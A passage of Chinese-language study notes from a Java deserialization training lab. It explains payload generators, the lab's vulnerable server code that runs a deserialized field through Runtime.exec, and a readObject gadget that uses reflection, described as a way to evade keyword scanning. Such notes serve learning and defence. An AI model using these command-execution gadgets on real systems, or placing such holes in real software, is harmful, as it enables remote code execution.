---
aliases:
  - "/knowledge/01-competition/practice/web/java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/java-deserialization-lab/"
---
# class 1
这个直接传入代码就行，能够任意执行
# class 2
无过滤反序列化 — 观察 Object.toString() 行为，理解反序列化基础流程
说明我们只需要写一个程序提交上去，能够反序列化就行
```java
package class02;  
  
import java.io.FileOutputStream;  
import java.io.ObjectOutputStream;  
import java.util.HashMap;  
import com.ctfstu.common.Logger;  
//直接从文件里面获取代码
/**  
 * 生成 class02 的 payload — 基础反序列化  
 * 目标: 上传任意可序列化对象，触发 toString() 显示内容  
 * 靶场: /class02/upload  
 * * 注意: 服务器只调 obj.toString()，不检查类型，所以用 HashMap 最稳  
 */  
public class GenPayload {  //定义类，要求与文件名称一直
    public static void main(String[] args) throws Exception {
	    //定义主函数，生成一个主函数
	    //throws Exception的意思是可能出现异常，但是暂时不处理，交给调用者处理
        Logger.setLogLevel(Logger.DEBUG);  //提示字段，可以不加
        HashMap<String, String> map = new HashMap<>();  
        map.put("msg", "反序列化成功！");  
  
        ObjectOutputStream oos = new ObjectOutputStream(  
                new FileOutputStream("class02.ser"));  
        oos.writeObject(map);  
        oos.close();  
  
        System.out.println("✅ 已生成: class02.ser");  
    }  
}
```
HashMap是使用的一个反序列化单独创建的一个可以理解为字典的对象
所以往这个对象里面直接放置两个函数就行了

`ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("class02.ser"));` 
代码等价于下面的代码
```java
FileOutputStream fos =
        new FileOutputStream("class02.ser");

ObjectOutputStream oos =
        new ObjectOutputStream(fos);
```
`FileOutputStream`是文件输出流，直接输出到这个文件
`ObjectOutputStream`是对象输出流，把任意一个对象输出到文件里面去

java创建类型方法
FileOutputStream fos相当于定义一个名叫fos的FileOutputStream
但是只有定义没有赋值
new相当于在内存中创建对象
可以理解为FileOutputStream fos只能保存一个地址，但是如果你真的需要一个新的对象必须要new创建一个
java里面建议链式调用，不能够直接一句话写完

# class 3
```java
package class03;  
  
import com.ctfstu.common.Student;  
import java.io.FileOutputStream;  
import java.io.ObjectOutputStream;  
import com.ctfstu.common.Logger;  
  
/**  
 * 生成 class03 的 payload — getName() → 命令执行  
 * 目标: 上传 Student 对象，靶场调用 getName() 获取命令后 exec  
 * 靶场: /class03/upload  
 */public class GenPayload {  
    public static void main(String[] args) throws Exception {  
        Logger.setLogLevel(Logger.DEBUG);  
        // 将 name 设为要执行的系统命令  
        Student student = new Student("id", 18);  
  
        ObjectOutputStream oos = new ObjectOutputStream(  
                new FileOutputStream("class03.ser"));  
        oos.writeObject(student);  
        oos.close();  
  
        System.out.println("✅ 已生成: class03.ser");  
    }  
}
```
和上面一道题目差不多，区别在于会把name当成命令直接执行
找到原代码
```java
String cmd = null;  
if (obj instanceof Student) {  
    cmd = ((Student) obj).getName();  
}  
  
if (cmd != null) {  
    html.append("<div class=\"result-item\">")  
        .append("<div class=\"result-label\">⚡ 尝试执行命令:</div>")  
        .append("<div class=\"result-value\">").append(cmd).append("</div>")  
        .append("</div>");  
  
    Process process = Runtime.getRuntime().exec(cmd);  
    try (BufferedReader reader = new BufferedReader(  
            new InputStreamReader(process.getInputStream()))) {  
        String line;  
        while ((line = reader.readLine()) != null) {  
            html.append("<br>后台: ").append(line);  
        }  
    }  
    process.waitFor();  
}
```
这个里面的两行代码，第一行是getName的获取name
第二个是`Process process = Runtime.getRuntime().exec(cmd);`
直接把cmd通过Runtime运行
`Runtime`Java 标准库中的类：`java.lang.Runtime`，代表当前 JVM 的运行环境。
`getRuntime()` `Runtime` 的静态方法，返回当前 JVM 对应的唯一 `Runtime` 实例。
其中jvm是执行java字节码的核心虚拟机

# class 4
```js
    /** 自定义 readObject — 反序列化时自动执行命令 */  
    private void readObject(java.io.ObjectInputStream a)  
            throws IOException, ClassNotFoundException {  
        a.defaultReadObject();  
        Runtime.getRuntime().exec(name);  
    }  
}
```
这里直接通过Runtime执行程序
说明可以直接将name写成需要运行的代码的名称
这里不能够直接回显输出
所以其实直接照抄上一道题目的payload就行了
只不过需要改成一个能够回显的地址就行了

两者的区别是class3里面的Servlet把回显输出了，而class4里面的返回值根本就没有输出
这种时候只能直接输出
# class 5
```js
// ========================
    // 反射版 readObject：
    // 用反射调用链替代直接 Runtime.exec()
    // ========================
    private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
        in.defaultReadObject();

        try {
            // 第一步：通过字符串获取 Runtime 类（可躲避关键字扫描）
            Class<?> runtimeClass = Class.forName("java.lang.Runtime");

            // 第二步：获取 getRuntime() 方法
            Method getRuntimeMethod = runtimeClass.getMethod("getRuntime");

            // 第三步：调用 getRuntime() 获取 Runtime 实例
            Object runtimeObj = getRuntimeMethod.invoke(null);

            // 第四步：获取 exec(String) 方法
            Method execMethod = runtimeClass.getMethod("exec", String.class);

            // 第五步：反射执行命令
            execMethod.invoke(runtimeObj, this.name);
        } catch (Exception e) {
            throw new RuntimeException("反射执行命令失败", e);
        }
    }
```
这部分就是关键代码，通过反射来代替Runtime.exec()
反射是指在程序运行过程中，获取类的信息并且动态的创建对象，调用方法，访问/修改字段
## 反射
要理解class5，必须先从反射开始
### class类
class类是一个特殊的对象，每一个类在JVM（加载器）里面被加载了以后，JVM就会为这个类生成唯一一个class对象，用来描述这个类长什么样子，叫什么名字，有哪些方法，字段，构造器，父类，接口，注解等等

```
Class<?> a = String.class;                  // 1. 类字面量
Class<?> b = "hi".getClass();               // 2. 从实例反查
Class<?> c = Class.forName("java.lang.String");  // 3. 从字符串
```
这三个其实描述的是同一个string的class对象
第一个是直接获取string这个类的class对象
第二个是获取‘hi’这个字符串运行的时候的类string
第三个是接受一个类名，然后直接把这个类名给类加载器，他把自己的搜索路径翻译出来一个交给jvm定义成class对象，